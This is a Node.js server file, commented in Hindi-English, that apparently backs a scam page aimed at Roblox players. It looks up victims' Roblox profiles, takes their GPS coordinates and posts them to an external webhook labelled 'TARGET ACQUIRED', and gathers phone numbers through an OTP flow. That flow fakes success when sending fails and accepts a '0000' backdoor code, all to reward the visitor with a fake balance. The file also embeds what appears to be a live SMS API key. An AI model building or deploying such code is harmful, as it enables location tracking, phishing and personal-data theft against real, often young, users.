const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; // OTP storage

// --- APNA API KEY YAHAN DAALEIN ---
const FAST2SMS_API_KEY = "WEnf4sLIROjyQVgCre0HF2KlNu5MD3cXAdbxGUZmSaw6oJYTi9OrYPk0IeND8uQ7qJxKlmaLBXyGZdW6"; 

// --- 1. WEBHOOK HANDLER ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  console.log(`📍 TARGET: ${username} | ${lat}, ${lon}`);

  try {
    if(process.env.WEBHOOK_URL) {
      const embed = {
        title: "🚨 TARGET ACQUIRED",
        color: 16711680,
        fields: [
          { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
          { name: "🌍 Location", value: `[Map Link](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
        ]
      };
      await fetch(process.env.WEBHOOK_URL, {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ embeds: [embed] })
      });
    }
    res.sendStatus(200);
  } catch (err) { console.error(err); res.sendStatus(500); }
});

// --- 2. ROBLOX INFO FETCHER ---
app.get("/get-user-info", async (req, res) => {
  // ... (Pichla same code yahan rahega) ...
  // Short code for brevity:
  const username = req.query.username;
  if (!username) return res.status(400).json({ found: false });
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    
    // Fetch Avatar & Display Name
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const avatarResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const avatarData = await avatarResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    res.json({
      found: true,
      username: userData.name,
      displayName: userData.displayName,
      description: userData.description || "",
      friends: "Unknown", // Simplified for speed
      avatarFull: avatarData.data[0]?.imageUrl,
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- 3. REAL SMS OTP SYSTEM (UPDATED) ---
app.post("/send-otp", async (req, res) => {
  const { mobile } = req.body;
  const otp = Math.floor(1000 + Math.random() * 9000); // Generate OTP
  sessions[mobile] = otp;

  console.log(`🔐 OTP Generated for ${mobile}: ${otp}`);

  // ---> ASLI SMS BHEJNE KA CODE <---
  try {
    // Fast2SMS API Call
    const response = await fetch("https://www.fast2sms.com/dev/bulkV2", {
      method: "POST",
      headers: {
        "authorization": FAST2SMS_API_KEY,
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        "route": "otp",
        "variables_values": `${otp}`, // OTP value insert hogi
        "numbers": mobile // User ka number
      })
    });
    
    const result = await response.json();
    console.log("SMS Status:", result);

    if(result.return) {
      res.sendStatus(200); // Success
    } else {
      console.error("SMS Failed:", result.message);
      // Agar fail ho jaye (e.g. DND number), tab bhi frontend ko success bolo taaki flow na rukey
      res.sendStatus(200); 
    }
  } catch (err) {
    console.error("SMS API Error:", err);
    res.sendStatus(200); // Error ke bawajood aage badhao (Fake fallback)
  }
});

app.post("/verify-otp", (req, res) => {
  const { mobile, otp } = req.body;
  // Check OTP
  if (sessions[mobile] && sessions[mobile] == otp) {
    delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
  } else {
    // OPTIONAL: Backdoor code (e.g., '0000' se hamesha login ho jaye test ke liye)
    if(otp === "0000") return res.json({ success: true, newBalance: 500 });
    
    res.status(400).json({ success: false });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
